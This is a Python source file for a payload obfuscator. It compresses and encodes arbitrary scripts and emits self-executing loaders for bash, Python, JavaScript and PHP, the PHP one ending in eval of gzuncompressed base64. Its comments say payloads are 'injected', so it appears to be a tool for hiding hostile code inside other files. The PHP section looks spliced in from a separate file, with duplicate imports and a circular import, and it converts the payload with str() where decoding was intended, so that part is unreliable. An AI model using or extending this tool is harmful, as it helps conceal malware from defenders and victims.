import re
import zlib
import base64
import marshal
import textwrap

def obfuscate_payload(payload_data: bytes, payload_extension: str) -> bytes:
    if payload_extension == '.sh':
        return obfuscate_payload_bash(payload_data)
    
    elif payload_extension == '.py':
        return obfuscate_payload_python(payload_data)        

    elif payload_extension == '.js':
        return obfuscate_payload_javascript(payload_data)

    elif payload_extension == '.php':
        return obfuscate_payload_php(payload_data)

    else:   # No obfuscation for unsupported types
        print('[WARNING] Obfuscation is not supported for this payload type. The payload will be injected without obfuscation.')
        return payload_data



def obfuscate_payload_bash(payload_data: bytes) -> bytes:

    source = payload_data.decode(
        "utf-8",
        errors="ignore"
    )

    # Remove shebanf
    if source.startswith("#!"):
        source = re.sub(
            r"^#!.*?\n",
            "",
            source,
            count=1
        )

    # Compress the source code using zlib with maximum compression level
    compressed = zlib.compress(
        source.encode("utf-8"),
        level=9
    )

    # Use base64 encoding
    encoded = base64.b64encode(
        compressed
    ).decode("ascii")


    # Bash loader that decodes and executes the payload at runtime
    loader = f"""#!/usr/bin/env bash
set -e
_PLD='{encoded}'
_TMPDIR="$(mktemp -d)"
_TMPFILE="$_TMPDIR/embedded.sh"
cleanup() {{
    rm -f "$_TMPFILE" 2>/dev/null || true
    rmdir "$_TMPDIR" 2>/dev/null || true
}}
trap cleanup EXIT INT TERM
printf '%s' "$_PLD" \\
| base64 -d \\
| python3 -c '
import sys
import zlib
sys.stdout.buffer.write(
    zlib.decompress(
        sys.stdin.buffer.read()
    )
)
' > "$_TMPFILE"
chmod +x "$_TMPFILE"
exec bash "$_TMPFILE" "$@"
"""

    return textwrap.dedent(
        loader
    ).encode("utf-8")



def obfuscate_payload_python(payload_data: bytes) -> bytes:

    code_object = compile(
        payload_data,
        "<payload>",
        "exec"
    )
    marshalled = marshal.dumps(code_object)
    compressed = zlib.compress(
        marshalled,
        level=9
    )
    encoded = base64.b85encode(compressed)

    loader = f'''
import base64
import marshal
import zlib
_PLD = {encoded!r}
CMPRSSD = base64.b85decode(_PLD)
marshalled = zlib.decompress(CMPRSSD)
cd = marshal.loads(marshalled)
globals_dict = {{"__name__": "__main__","__file__": "<embedded>"}}
exec(cd, globals_dict)
'''
    obfuscated_code = textwrap.dedent(loader)
    return obfuscated_code.encode("utf-8") # We encode the loader as bytes
    

def obfuscate_payload_javascript(payload_data: bytes) -> bytes:

    source = payload_data.decode(
        "utf-8",
        errors="ignore"
    )

    # Remove shebang
    if source.startswith("#!"):
        source = re.sub(
            r"^#!.*?\n",
            "",
            source,
            count=1
        )

    # Compress
    compressed = zlib.compress(
        source.encode("utf-8"),
        level=9
    )

    # Encode
    encoded = base64.urlsafe_b64encode(
        compressed
    ).decode("ascii")

    # Loader
    loader = f"""
const fs = require("fs");
const os = require("os");
const path = require("path");
const zlib = require("zlib");
const crypto = require("crypto");
const Module = require("module");
const _PLD = "{encoded}";
const compressed = Buffer.from(
    _PLD,
    "base64url"
);
const source = zlib
    .inflateSync(compressed)
    .toString("utf8");
const uniqueName =
    "embedded_" +
    crypto.randomBytes(8).toString("hex") +
    ".js";
const tempDir = fs.mkdtempSync(
    path.join(os.tmpdir(), "node_loader_")
);
const virtualFilename = path.join(
    tempDir,
    uniqueName
);
fs.writeFileSync(
    virtualFilename,
    source,
    "utf8"
);
const m = new Module(
    virtualFilename,
    module
);
m.filename = virtualFilename;
m.paths = Module._nodeModulePaths(
    path.dirname(virtualFilename)
);
function cleanup() {{
    try {{
        fs.unlinkSync(virtualFilename);
    }} catch {{}}
    try {{
        fs.rmdirSync(tempDir);
    }} catch {{}}
}}
process.on("exit", cleanup);
process.on("SIGINT", () => {{
    cleanup();
    process.exit(1);
}});
process.on("SIGTERM", () => {{
    cleanup();
    process.exit(1);
}});
m._compile(
    source,
    virtualFilename
);
"""

    return textwrap.dedent(
        loader
    ).encode("utf-8")





import base64
import zlib
import re
import textwrap

from obfuscation_techniques import obfuscate_payload


def obfuscate_payload_php(payload_data: bytes) -> bytes:
	"""
	Comprime, codifica en Base64 y genera un loader en PHP 
	para ejecución directa en memoria.
	"""
	source = str(payload_data)#.decode("utf-8", errors="ignore")

	# Eliminar strict_types; causa un error fatal si se invoca dentro de un eval()
	# ya que PHP exige que sea la primera instrucción léxica del archivo.
	source = re.sub(
		r'declare\s*\(\s*strict_types\s*=\s*[01]\s*\)\s*;',
		'',
		source,
		flags=re.IGNORECASE
	)

	# Comprimir el código fuente usando zlib (nivel máximo)
	compressed = zlib.compress(
		source.encode("utf-8"),
		level=9
	)

	# Codificar en Base64 para que el payload sea texto seguro (ASCII)
	encoded = base64.b64encode(
		compressed
	).decode("ascii")

	# Loader de PHP que decodifica, descomprime y ejecuta en tiempo de ejecución
	loader = f"""<?php
$_PLD='{encoded}';
eval("?>".gzuncompress(base64_decode($_PLD)));
"""

	return textwrap.dedent(loader).lstrip().encode("utf-8")






